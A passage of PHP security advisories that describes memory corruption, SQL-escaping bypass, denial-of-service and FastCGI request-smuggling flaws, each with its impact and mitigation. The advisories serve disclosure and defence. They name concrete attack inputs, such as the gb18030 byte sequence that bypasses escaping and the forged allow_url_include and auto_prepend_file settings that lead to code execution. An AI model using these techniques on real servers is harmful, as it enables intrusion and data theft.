An attacker can test for the existence of files or directories accessible to the PHP process without authentication or interaction by another user. The application must start a session using the native files handler with `session.use_strict_mode=1`. On POSIX systems, the directory needed to traverse past the `sess_` prefix must already exist and be known to the attacker. Strict mode is not enabled by default, although enabling it is recommended for session security.

The demonstrated remote impact is limited to path-existence disclosure. It does not disclose file contents or directly modify the probed files.

### Affected versions

The vulnerable strict-mode existence check was introduced in PHP 5.5.2. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, reject incoming session IDs that contain characters other than ASCII letters, digits, commas, and hyphens before calling `session_start()`. Apply the same validation to any other untrusted value passed to `session_id()`. Keep the session storage directory dedicated to session data and prevent untrusted users from creating directories in it. Disabling strict mode removes this particular existence check but weakens protection against session fixation and is not recommended as a general workaround.


## GHSA-q3c8-9r63-7m6r — PHP Apache module memory corruption after an included script is aborted
- CVE: CVE-2026-150630 | Severity: critical | CVSS: None `None` | CWE: CWE-416, CWE-460
- Published: 2026-12-17T14:13:28Z | URL: https://github.com/php/php-src/security/advisories/GHSA-q3c8-9r63-7m6r
- Affected other/sapi-apache2handler: vulnerable < 8.2.37 patched 8.2.37
- Affected other/sapi-apache2handler: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/sapi-apache2handler: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/sapi-apache2handler: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/sapi-apache2handler: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: arnaud-lb, bukka

### Summary

PHP running as an Apache module can continue executing a script after a PHP script that it included through `virtual()` or SSI was aborted. The aborted include leaves shared variables and the VM stack in an invalid state. An attacker who can trigger this through a reachable application path may cause memory corruption, disclose process memory, or execute arbitrary code with the Apache worker's privileges.

This issue affects the `apache2handler` SAPI, commonly called `mod_php`. PHP-FPM and PHP-CGI do not use this in-process Apache include mechanism.

### Details

PHP subrequests invoked through `virtual()` or an SSI output filter can run inside an already active PHP request and share its variables. If the included script is aborted while executing, the Apache handler returns to its caller without completing the normal cleanup and restoration of that shared state. Continued execution can access freed values or write outside a VM-stack allocation.

An included script is aborted in this way by a fatal error that is not an uncaught exception, such as `trigger_error()` with `E_USER_ERROR` or an exceeded execution time limit. It is also aborted when the client closes the connection while the included script is sending output and `ignore_user_abort` is not enabled. The closed connection needs no error in the application.

The fix prevents the affected PHP execution from continuing after an unfinished include. Apache finishes handling the subrequest before PHP terminates the owning execution. The including script still continues when the included script exits, ends with an uncaught exception or exceeds the memory limit, because the included script has unwound normally in those cases.

### Impact

Exploitation requires an application that runs a PHP include-style subrequest while PHP is active. The attacker has to abort the included script, either by triggering a fatal error in it or by closing the connection while it is sending output. In the second case the attacker does not receive the rest of the response. The resulting impact depends on how the application subsequently uses its variables and execution state. A PHP-backed ErrorDocument is not required.

Worker crashes, process-memory disclosure, and attacker-influenced writes have been reproduced. Native command execution has also been demonstrated in a controlled application with the normal allocator, ASLR, and Full RELRO enabled. The demonstrated chain depends on suitable application behavior and knowledge of the deployed binaries. It is not a universal exploit for every use of `virtual()`.

### Affected versions

The Apache handler has caught the abort of an included script and returned to the including script since PHP 4.3.4. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a temporary workaround, avoid application paths that include PHP through `virtual()` or SSI while another PHP script is executing. Disabling `virtual()` alone does not prevent PHP-backed SSI includes. Enabling `ignore_user_abort` removes only the closed connection trigger. Moving PHP execution to PHP-FPM avoids the affected Apache module path.


## GHSA-72xx-jh52-448m — JIT memory corruption after a process is terminated during a compilation
- CVE: CVE-2026-150691 | Severity: critical | CVSS: None `None` | CWE: CWE-459, CWE-825
- Published: 2026-12-17T14:13:25Z | URL: https://github.com/php/php-src/security/advisories/GHSA-72xx-jh52-448m
- Affected other/ext-opcache: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-opcache: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-opcache: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-opcache: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-opcache: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: dunglas, arnaud-lb, bukka

### Summary

While the OPcache JIT compiles a function or a trace at run time, it stores pointers to memory of the compiling process in function data that is kept in shared memory. If that process is terminated before the compilation finishes, the pointers stay there and other PHP processes use them in their own compilations as if they pointed to their own memory. The affected processes crash, and their replacements keep crashing on the same code until PHP is restarted. Where the stale pointers meet data of the current process instead of unmapped memory, the result is memory corruption that could potentially lead to remote code execution.

The issue requires the JIT to be enabled, which is not the default, and a server where several PHP processes share one OPcache instance. This is the case for PHP-FPM and for the Apache module, including Apache with a threaded MPM and a thread-safe PHP module. One of those processes has to be terminated in the middle of a compilation, which an attacker cannot cause directly.

### Details

When the JIT compiles at run time, which includes the tracing JIT, each cached function has a structure in shared memory for the results of its analysis. During a compilation the JIT fills it with the control-flow graph, the SSA form, the type information and the call information of the function. This data is allocated in the private memory of the compiling process, and the structure is cleared again when the compilation ends.

A process that is terminated in between leaves the structure filled. The tracing JIT treats a function whose structure is already filled as analysed and reuses the data when a trace enters that function or returns to it. The function JIT adds the calls it finds to the lists that are already present and then walks them. In both cases a later compilation, in any process, follows pointers that were only meaningful in the process that no longer exists. They refer to unmapped memory or to unrelated data of the current process. Nothing clears the structure afterwards, so every process that compiles code involving the function is affected.

The processes that share an OPcache instance are started from the same parent and lay out their memory in a similar way. The stale pointers therefore often fall into the memory that the current process uses for the request it is handling, which can hold data sent by a client. The JIT takes the types of values from the data it finds there and generates machine code that relies on them. With wrong type information that code treats a value as a different type than it has.

The fix keeps a list in shared memory of the structures that the running compilation writes to. A structure is added to the list before it is filled, and every compilation first clears the structures that the list still names from a compilation that did not finish.

### Impact

An attacker has to get a process terminated while it is compiling and has no direct way to do that.

The most practical route is a threaded server, such as Apache with the worker or event MPM and a thread-safe PHP module. There a crash in one thread ends the whole process, including any thread that is inside a compilation at that moment. An attacker who can crash PHP through an unrelated bug chooses the moment of the crash and can repeat it while other requests make the JIT compile code. The shared memory belongs to the parent process of the server, so the process that replaces the crashed one and the other server processes use the data that was left behind. A server that consists of a single process loses the shared memory together with that process and is not affected in this way.

Without threads, a crash from an unrelated bug does not fall into a compilation of the same process, so the termination has to come from outside. The most likely case is PHP-FPM, which kills a worker with SIGTERM when `request_terminate_timeout` expires. That setting is not set by default. A remote client that can send requests running longer than the timeout gets a worker killed each time but cannot choose the moment of the kill, and compiling a function or a trace takes a short time, mostly while the JIT is warming up after a start. This makes a deliberate trigger very difficult. Any other termination of a process during a compilation has the same impact, for example by the out-of-memory killer of the operating system.

Once it has happened, a request that makes a process compile code involving the affected function usually terminates that process with a segmentation fault. The SAPI replaces the worker and the replacement fails in the same way, so the affected part of the application can stay unavailable until PHP is restarted.

A client whose request data ends up where the stale pointers point can go further than a crash. In a test setup a worker was terminated at a chosen point of a compilation, and the memory layout of the workers had been measured beforehand on the same build. With address space layout randomisation enabled, requests from a second client disclosed an address in the memory of the worker, read a value from that memory that the application does not output, and made the worker jump to an address chosen by the client. Command execution was not demonstrated, but it has to be considered possible from that point. Such an attack needs knowledge of the PHP build and of the application code that gets compiled.

The JIT is disabled by default because `opcache.jit_buffer_size` is 0, and since PHP 8.5 also because `opcache.jit` is `disable`. Installations that have not enabled it are not affected.

### Affected versions

The JIT has stored this data in shared memory since it was added in PHP 8.0.0. This is based on code inspection.

Versions before PHP 8.2.35, 8.3.36, 8.4.27 and 8.5.12 can also get into this state without a terminated process, when a request exceeds `memory_limit` during a compilation.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, restarting or reloading PHP clears the stale data once workers start crashing. In PHP-FPM, `emergency_restart_threshold` and `emergency_restart_interval` can do this automatically. `opcache_reset()` is not sufficient when preloading is used, because preloaded functions keep their data. Disabling the JIT with `opcache.jit=disable` or `opcache.jit_buffer_size=0` removes the issue.



## GHSA-846w-7xwm-8x7c — OPcache shared cache type confusion can crash PHP workers
- CVE: CVE-2026-150690 | Severity: medium | CVSS: None `None` | CWE: CWE-362, CWE-843
- Published: 2026-12-17T14:13:22Z | URL: https://github.com/php/php-src/security/advisories/GHSA-846w-7xwm-8x7c
- Affected other/ext-opcache: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-opcache: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-opcache: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-opcache: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-opcache: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: iloveleon19, bukka, arnaud-lb

### Summary

PHP applications using OPcache can crash when requests look up cached scripts while other requests add or change entries in the shared script cache. An unauthenticated remote attacker can increase the chance of hitting the issue by sending concurrent requests that cause previously uncached scripts to be loaded, for example during deployment, worker reloads, or application cache generation.

### Details

OPcache allows several processes or threads to read its shared script cache while another execution context updates it. A new entry can become visible before all of its fields are ready. Updating an existing entry to refer to another cached script also changes its data pointer and the flag describing that pointer separately. A reader can consequently treat a cache entry as a compiled script and access invalid memory.

A related case occurs when an existing alias points to an entry that is later changed into another alias. The old lookup code does not fully resolve the resulting chain. This can leave a cached path that continues to fail after the original request has ended.

The issue has been observed in production on ARM64 and reproduced on x86-64. It affects shared OPcache use by concurrent processes or threads and is not limited to thread-safe PHP builds. The fix publishes entries atomically, stores an entry's pointer and its type together, and makes readers resolve alias chains consistently.

### Impact

Successful exploitation can terminate a PHP worker and fail the requests it was handling. Repeated failures can temporarily reduce service availability while workers are replaced. An invalid alias chain can cause further requests to fail until the affected shared cache is cleared.

Exploitation through HTTP depends on a reachable application path that loads scripts while the relevant cache entries are being created or changed. A deployment, cache reset, or feature that generates PHP cache files can supply that condition. Repeating requests to an unchanged, fully cached script does not by itself create new cache transitions. The assessed remote impact is denial of service through process crashes.

### Affected versions

The affected shared-cache design was present when OPcache was bundled with PHP 5.5.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Disabling OPcache with `opcache.enable=0` in the server configuration avoids the affected shared-cache path. Restarting the PHP service clears an existing invalid shared-cache state. Draining traffic during deployment and warming the cache before restoring normal concurrency can reduce exposure, but does not prevent later application-driven cache insertions or updates.


## GHSA-2pc2-jj6q-5rph — MySQL string escaping bypass with the gb18030 charset can lead to SQL injection
- CVE: CVE-2026-151070 | Severity: critical | CVSS: None `None` | CWE: CWE-89, CWE-116
- Published: 2026-12-17T14:13:20Z | URL: https://github.com/php/php-src/security/advisories/GHSA-2pc2-jj6q-5rph
- Affected other/ext-mysqlnd: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-mysqlnd: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-mysqlnd: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-mysqlnd: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-mysqlnd: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: KentarouTakeda, kahsein, br1p4v3s1, schubertnico, yutljp, voidfnc, arnaud-lb, bukka, XMRhapsody0807

### Summary

PHP's MySQL native driver (mysqlnd) can fail to escape a string correctly when the connection uses the `gb18030` character set. A byte that starts a multibyte character but is not followed by a valid continuation is left unescaped, and the MySQL server combines it with the backslash that PHP adds in front of the following quote. Applications that rely on `mysqli_real_escape_string()`, `PDO::quote()` or PDO emulated prepared statements on such a connection may allow an unauthenticated attacker to inject SQL.

### Details

In `gb18030`, a byte in the range 0x81 to 0xFE starts a two-byte or four-byte character, and the backslash (0x5C) is a valid second byte of a two-byte character. When PHP escapes a string for a multibyte connection character set, it copies complete characters unchanged. A lead byte that does not start a complete character is supposed to get a backslash of its own, so that the server cannot join it with the byte that follows. For `gb18030` this check never matched and such a lead byte was copied as it is.

For example, the input bytes `0x81 0x27`, a lead byte followed by a single quote, are escaped to `0x81 0x5C 0x27`. The server reads `0x81 0x5C` as one character, so the quote ends the string literal and the rest of the input is parsed as SQL. A four-byte character that is cut short has the same effect, because its third byte is a lead byte as well.

The affected escaping is used by `mysqli_real_escape_string()`, `mysqli::real_escape_string()` and their aliases, by `PDO::quote()`, and by PDO_MySQL when it emulates prepared statements, which is its default. With emulation, PHP quotes the bound parameters itself and sends the complete statement as text. Statements prepared on the server, such as those created with `mysqli_prepare()` or with `PDO::ATTR_EMULATE_PREPARES` disabled, send their parameters separately from the SQL text and are not affected.

A connection uses `gb18030` when the application selects it, for example with `mysqli_set_charset()` or the `charset` option of the PDO DSN. It also uses `gb18030` when no character set is selected and `gb18030` is the default character set of the server, because the driver then adopts the server default. The other multibyte character sets in which the backslash can be a trail byte, `gbk`, `big5`, `sjis` and `cp932`, are escaped correctly.

The fix escapes every `gb18030` lead byte that does not start a complete character, as is already done for the other multibyte character sets. The escaped form of valid `gb18030` text does not change.

PDO_MySQL can also be built against the MySQL client library instead of the native driver. It then uses the escaping of that library, which is not part of PHP and is not changed by this fix. MySQL addressed the same problem in its client library as Bug#40155372.

### Impact

Exploitation requires an application that uses `gb18030` as the connection character set and places request-controlled strings into SQL statements through the affected escaping functions or through emulated prepared statements. The attacker only has to send a value containing a byte sequence that is not valid `gb18030`. No authentication or interaction by another user is required unless the application itself demands it. Applications that use PDO prepared statements with the default settings are exposed without any unsafe coding on their part.

Successful exploitation lets the attacker change the SQL statement that the application runs. Depending on the statement and the privileges of the database account, the attacker can read or modify data in the database and bypass checks that are implemented in SQL, such as a login query.

Only the connection character set matters. Connections that use `utf8mb4` or any character set other than `gb18030` are not affected, even when the tables store their data in `gb18030`.

### Affected versions

Support for `gb18030` was added to the MySQL native driver in PHP 5.6.0 and the issue has been present since then. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, use `utf8mb4` as the connection character set where possible. The server converts between the connection character set and the character set of the tables, so data stored in `gb18030` remains usable. If `gb18030` is the default character set of the server, select the connection character set explicitly.

Where the connection has to stay on `gb18030`, use statements prepared on the server by setting `PDO::ATTR_EMULATE_PREPARES` to `false` or by using `mysqli_prepare()` instead of escaping. Alternatively, reject input that is not valid `gb18030` before it is used in a statement, for example with `mb_check_encoding($value, 'GB18030')`.

Installations where PDO_MySQL is built against the MySQL client library need an updated version of that library.


## GHSA-2j6r-mvv5-p6pf — SOAP WSDL schema group references resolved without a depth limit can crash PHP
- CVE: CVE-2026-151056 | Severity: medium | CVSS: None `None` | CWE: CWE-674
- Published: 2026-12-17T14:13:16Z | URL: https://github.com/php/php-src/security/advisories/GHSA-2j6r-mvv5-p6pf
- Affected other/ext-soap: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-soap: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-soap: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-soap: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-soap: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: bukka, alexandre-daubois, iliaal, Saku0512

### Summary

PHP's SOAP extension follows `xsd:group` and `xsd:attributeGroup` references in the schema of a WSDL document without a depth limit. A group that refers back to itself, or a sufficiently long chain of groups that refer to one another, makes the extension recurse until the native stack is exhausted and the PHP process is terminated. An attacker who controls a WSDL that an application loads with `SoapClient` or `SoapServer` can crash the process handling that request.

### Details

XML Schema lets a named group of elements or attributes be reused by reference. The SOAP extension reads the schema first and resolves these references in a second pass. To resolve a reference to an `xsd:group` it resolves the referenced group, which in turn resolves every reference that group contains. References to an `xsd:attributeGroup` are followed in the same recursive way. The depth of this recursion is not limited.

A group that refers to itself, directly or through other groups, is followed without end. PHP 8.4.26, 8.5.11 and 8.6.0 detect such a cycle and reject the schema. PHP 8.2 and 8.3 did not receive that change and still crash.

A chain of distinct groups, each referring to the next one, contains no cycle and is followed to its end on every version. With the default 8 MiB stack a chain of some tens of thousands of groups is enough, and fewer are needed where threads have smaller stacks. Every group in the chain can be declared at the top level of the schema, so the document stays only a few levels deep and the limits on XML nesting depth do not apply.

The order of the declarations can move the crash. If each group is declared before the one that refers to it, every reference is already resolved when it is followed and loading succeeds, but the resulting content model is as deep as the chain. Code that walks this model recursively then overflows the stack later, for example in `SoapClient::__getTypes()`.

The fix adds the cycle check to PHP 8.2 and 8.3. On all branches it limits both the recursion that resolves group and attribute group references and the depth of the resulting content model to 2048 levels. A schema that exceeds the limit is rejected with the error `Parsing Schema: nesting level too deep`, which `SoapClient` raises as a `SoapFault` and `SoapServer` returns as a SOAP fault. As a compatibility consequence, schemas with more than roughly 500 chained group references or 2000 chained attribute group references no longer load. Ordinary WSDL documents are far below these numbers.

A top-level attribute declaration that refers to itself is a separate issue tracked as GHSA-m3cq-rxj5-32q9.

### Impact

Exploitation requires an application that loads a WSDL whose content the attacker controls. That is the case for a malicious or compromised SOAP service whose WSDL the application consumes, for an attacker who can modify a WSDL fetched over plain HTTP in transit, and for an application that accepts a WSDL location from its users. In most cases the crash happens while the `SoapClient` or `SoapServer` object is constructed, before any SOAP call is made. It needs no credentials for the application itself.

The PHP process that loads the document is terminated and the request it was handling fails. Process managers such as PHP-FPM and Apache start a replacement worker. On thread-based deployments the other requests running in the same process fail as well. A WSDL that fails to load is never stored in the WSDL cache, so every request that loads it crashes for as long as the document is served. No memory corruption, confidentiality impact or integrity impact was observed.

### Affected versions

The unbounded recursion has been present since support for group and attribute group references was added to the SOAP extension in PHP 5.0.0. This is based on code inspection. PHP 8.4.26 and later, 8.5.11 and later, and 8.6.0 already reject cyclic references and are affected only by long chains.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, load WSDL documents only from sources you trust and do not pass a WSDL location supplied by users to `SoapClient` or `SoapServer`. Fetch remote WSDL documents and the schemas they import over HTTPS so that they cannot be replaced in transit. Keeping a reviewed local copy of a remote service's WSDL and its imported schemas, and loading that copy, removes the dependency on the remote document.

Non-WSDL mode does not parse a schema and is not affected.

## GHSA-588p-2r25-9crr — Mysqlnd over-reads in greeting and column definition packets
- CVE: CVE-2026-151083 | Severity: medium | CVSS: None `None` | CWE: CWE-125, CWE-130
- Published: 2026-12-17T14:13:13Z | URL: https://github.com/php/php-src/security/advisories/GHSA-588p-2r25-9crr
- Affected other/ext-mysqlnd: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-mysqlnd: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-mysqlnd: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-mysqlnd: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-mysqlnd: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: kamil-tekiela, arnaud-lb, bukka, jungmingi-lab, m0x41nos, fattylin0110, wtatarski

### Summary

PHP's MySQL native driver (mysqlnd) reads past the end of the server greeting when the packet ends inside the second part of the authentication scramble. The 1 to 11 bytes that are read become part of the scramble, and a malicious or compromised MySQL server can recover them from the `mysql_native_password` response of the client. This discloses stale memory of the PHP process to the server.

A second and much smaller disclosure exists in the parsing of result set column definitions. A column definition that is one byte short makes the driver read past the end of the packet, and the server can learn whether one of the bytes found there has one specific value.

Both mysqli and PDO MySQL are affected because they use mysqlnd. This advisory is limited to these two reads.

### Details

The server greeting carries the 20-byte scramble in two parts, and the second part is 12 bytes long. The driver copied all 12 bytes as soon as the packet contained at least one byte of that part. When the server sends fewer than 12 bytes and ends the packet there, the missing 1 to 11 bytes are taken from the memory that follows the packet.

A column definition packet contains six strings followed by a length byte and 12 bytes of fixed-length fields. The driver checked for 12 remaining bytes although it consumes 13. A packet that is one byte short leaves the parser one byte past the end of the packet, where it decodes a length-encoded integer from the bytes that follow. On 64-bit builds the packet is accepted only when the first of those bytes is `0xFB`, which is the encoding of NULL. With any other value the driver rejects the packet. The driver also read the length byte without checking that the packet still contained it, but that byte only decides whether a warning is raised.

The greeting is received into a 2048-byte buffer on the stack in PHP 8.2 and into the command buffer of the connection in PHP 8.3 and later. Column definitions are received into the command buffer, which is allocated on the heap and is 4096 bytes long by default (`mysqlnd.net_cmd_buffer_size`). Neither buffer is cleared before use. A read past a packet stays inside the buffer and sees what the buffer held before, unless the packet ends at the end of the buffer. In that case the read goes past the buffer.

The fix rejects a greeting that contains only a part of the second scramble part. It checks that a column definition contains the length byte and all 13 bytes before reading them. It also changes the copy of an OK packet message, which looked at the byte after the message before it checked the remaining length. That byte was never copied and did not change the result, so this part of the fix is a correction and does not address a disclosure.

### Impact

The attacker has to control or impersonate the MySQL server that the application connects to.

The client uses the scramble to compute its authentication response. With `mysql_native_password`, a party that knows the password of the account or the password hash stored by the server can test guesses for the unknown scramble bytes against that response. This was confirmed for one and two bytes per connection. The server chooses how many bytes are missing, and the length of the version string in the greeting decides where in the buffer the packet ends, so repeated connections can read different offsets. The disclosed bytes are stale stack contents in PHP 8.2 and stale heap contents in PHP 8.3 and later. They can include pointers and data from earlier use of that memory. Nothing is disclosed when the account has an empty password, because no response is computed from the scramble.

The column definition read discloses far less. The server learns only whether the byte that is tested has the value `0xFB`. When it has, the query succeeds and the client keeps using the connection. When it has not, the query fails and later commands on that connection fail without being sent, which the server can observe. The length of the packet decides which byte is tested.

No memory is written, and no crash was observed outside of memory checking tools such as AddressSanitizer or Valgrind.

### Affected versions

The greeting read has been present since mysqlnd was added in PHP 5.3.0. The column definition check has been one byte short since it was added in PHP 7.3.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, connect only to trusted MySQL servers. Using TLS with certificate verification prevents an attacker on the network path from reading the authentication response and from sending column definitions. It does not protect against a malicious or compromised server.

## GHSA-m3cg-vcm6-v2vc — Stale multibyte state in shell escaping can hang requests on ZTS builds
- CVE: CVE-2026-150185 | Severity: high | CVSS: None `None` | CWE: CWE-459, CWE-835
- Published: 2026-12-17T14:13:06Z | URL: https://github.com/php/php-src/security/advisories/GHSA-m3cg-vcm6-v2vc
- Affected other/ext-standard: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-standard: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-standard: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-standard: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-standard: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: ArtUkrainskiy, bukka, arnaud-lb

### Summary

On thread-safe (ZTS) builds, `escapeshellarg()` and `escapeshellcmd()` keep the multibyte conversion state of the worker thread between calls and between requests. An argument that ends in an incomplete multibyte character leaves that state pending. After the locale is restored at the end of the request, the next request on the same thread that calls either function can hang in `mbrlen()`. An unauthenticated attacker who can supply such an argument can take worker threads out of service one by one.

This is a denial of service issue. It is separate from the shell escaping bypass in CVE-2026-128988 (GHSA-8w5p-3fr7-83xp) and is fixed by the same change.

### Details

When PHP is built thread-safe, `php_mblen()` calls `mbrlen()` with a conversion state that is stored in the basic globals of the thread. Windows builds use the same shared state. The state is initialised when the thread is created and not at the start of each request. Other users such as `fgetcsv()` reset it before use, but the escaping loops in `escapeshellarg()` and `escapeshellcmd()` did not reset it before scanning a new string or after `mbrlen()` reported an invalid or incomplete sequence.

An input that ends in a lead byte, such as `escapeshellarg("photo\xB5")` after `setlocale(LC_CTYPE, 'zh_CN.gbk')`, leaves a partial character in the state. At request shutdown PHP restores the locale and keeps the state. The next call to either function on that thread, for example `escapeshellarg('hello')` in another request, passes a state created for the previous charset to `mbrlen()`, and glibc does not return from that call.

Without a locale change the pending state does not hang the next call. It makes that call misread its input, so that `escapeshellarg()` can return an empty argument for a valid string.

Non-thread-safe builds with glibc use `mblen()`, which starts from a fresh state on every call, and are not affected. The fix resets the conversion state before each string and after an invalid or incomplete sequence in both functions. On Windows the functions no longer use this state.

### Impact

Exploitation requires a thread-safe build whose threads serve more than one request, an application that passes request-influenced bytes to `escapeshellarg()` or `escapeshellcmd()`, and a multibyte locale such as GBK, GB18030, Big5 or Shift_JIS that the application selects with `setlocale()` in the first request. A later request on the same thread that calls either function does not complete. By repeating the sequence an attacker can hang every worker thread and make the application unavailable until the server is restarted.

The hang was reproduced with glibc. Windows builds share the conversion state in the same way, but the hang has not been confirmed there.

### Affected versions

The affected code has been present since PHP 5.2.6. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, on thread-safe builds avoid selecting a legacy multibyte locale with `setlocale()` in applications that pass request data to `escapeshellarg()` or `escapeshellcmd()`, or reject request data that is not valid in that charset before it is escaped. Non-thread-safe builds with glibc, such as PHP-FPM on most Linux distributions, are not affected.


## GHSA-qc49-hpvq-g2w6 — PHP-FPM request smuggling through an unread HTTP request body
- CVE: CVE-2026-129289 | Severity: critical | CVSS: None `None` | CWE: CWE-444, CWE-670
- Published: 2026-11-19T14:08:40Z | URL: https://github.com/php/php-src/security/advisories/GHSA-qc49-hpvq-g2w6
- Affected php/sapi-fpm: vulnerable < 8.2.36 patched 8.2.36
- Affected php/sapi-fpm: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/sapi-fpm: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/sapi-fpm: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: sphl, DavidKorczynski, Aviral2642, bukka, oerdnj, arnaud-lb

### Summary

PHP can fail to discard unread bytes from an HTTP request body before reusing a persistent PHP-FPM or LSAPI connection. In PHP-FPM, an unauthenticated attacker can make those bytes form a separate FastCGI request, bypass front-end routing and execute attacker-controlled PHP code with the privileges of the worker.

### Details

FastCGI and LSAPI connections can carry more than one request. Before accepting another request on the same connection, PHP must either consume the previous request body or close the connection.

Opening `php://input` creates a request-body stream, but PHP reads its contents lazily. During request shutdown, PHP incorrectly treated the existence of this stream as evidence that the body had already been handled and skipped the normal cleanup that discards unread input.

An attacker can combine this behaviour with a malformed `multipart/form-data` body that makes PHP's multipart parser stop at a predictable position. If the application then opens `php://input` without reading it to the end, attacker-controlled body bytes remain in the current backend request. This can occur in request frameworks that create an input stream before routing or authentication, even when the selected endpoint does not use the body.

When `FCGI_KEEP_CONN` is enabled, PHP-FPM preserves the connection and starts parsing another FastCGI request. The vulnerable implementation discarded its knowledge that it was still inside an `FCGI_STDIN` record, so a FastCGI message placed at the appropriate body offset was accepted as a new request. The front end never created or authorised this request.

The forged request controls FastCGI parameters including `SCRIPT_FILENAME`, `REMOTE_ADDR` and `PHP_ADMIN_VALUE`. If the attacker knows the path of an existing PHP script, they can set `allow_url_include=1` and `auto_prepend_file=php://input`, causing the forged request's own input to be executed as PHP. The changed administrator settings can also remain active for later requests served by the same worker. The shared request-cleanup error also affects LSAPI's persistent request lifecycle, but LSAPI does not use this FastCGI parameter mechanism.

The issue was introduced with lazy `php://input` handling in PHP 5.6.0. The fix drains input according to whether the body was fully consumed, independently of whether a `php://input` stream exists. PHP-FPM additionally closes a connection instead of accepting another request when the previous FastCGI input record is incomplete.

### Impact

Exploitation requires a front end that enables persistent backend connections and an application path that opens `php://input` without reading it fully. Relevant configurations include nginx with `fastcgi_keep_conn on`, Apache `mod_proxy_fcgi` with `enablereuse=on`, HAProxy FastCGI applications that retain backend connections, and LSAPI. Standard nginx and Apache configurations that close the FastCGI connection after each request are not affected by the demonstrated PHP-FPM attack.

For PHP-FPM, successful exploitation can execute attacker-controlled PHP code as the worker without another user's interaction or a non-default PHP configuration. It can also dispatch an existing PHP script outside the routes exposed by the front end, supply a forged client address to application access controls, or change administrator-level PHP settings for subsequent requests. The attack crosses the HTTP-to-PHP backend trust boundary using a single request. It does not require memory corruption, knowledge of memory addresses or a race condition.

For LSAPI, the shared cleanup error can leave body bytes on a persistent backend connection, desynchronising the request stream and disrupting subsequent requests. The `PHP_ADMIN_VALUE` chain used for PHP-FPM is not an LSAPI parameter path, so this advisory does not establish arbitrary code execution through LSAPI.

### Affected versions

The affected code has been present since PHP 5.6.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, disable backend connection reuse on the affected front end: leave nginx `fastcgi_keep_conn` disabled, leave Apache `enablereuse` disabled, or configure another FastCGI front end to close its backend connection after every request.

Reading `php://input` to the end before completing every request prevents the demonstrated unread-body condition, but error paths, resource exhaustion and application shutdown can make this unreliable as the sole mitigation. Do not expose PHP-FPM or LSAPI listeners directly to untrusted networks.


## GHSA-658j-r8rw-q6mx — Session serializer mismatch can lead to remote code execution
- CVE: CVE-2026-115560 | Severity: critical | CVSS: None `None` | CWE: CWE-20, CWE-502
- Published: 2026-11-19T14:08:31Z | URL: https://github.com/php/php-src/security/advisories/GHSA-658j-r8rw-q6mx
- Affected php/ext-session: vulnerable < 8.2.36 patched 8.2.36
- Affected php/ext-session: vulnerable >= 8.3.0, < 8.3.37 patched 8.3.37
- Affected php/ext-session: vulnerable >= 8.4.0, < 8.4.28 patched 8.4.28
- Affected php/ext-session: vulnerable >= 8.5.0, < 8.5.13 patched 8.5.13
- Credits: Dviros, oOSH4rpZOo, Haruka-Kaya, nvr0x5, h1-mrz, JacksonTai2007, Crain99, arnaud-lb, bukka, iluuu1994

### Summary

PHP's session upload progress feature can write attacker-controlled data using one session serialization format and later read it using another. A mismatched decoder can interpret part of a session key as serialized object data. An application with a suitable object gadget chain can then execute code with the privileges of the PHP worker.

This is a configuration-dependent deserialization issue, separate from the stale global state vulnerability in CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp). Session upload progress was introduced in PHP 5.4.0, so older unsupported releases may also be affected.

### Details

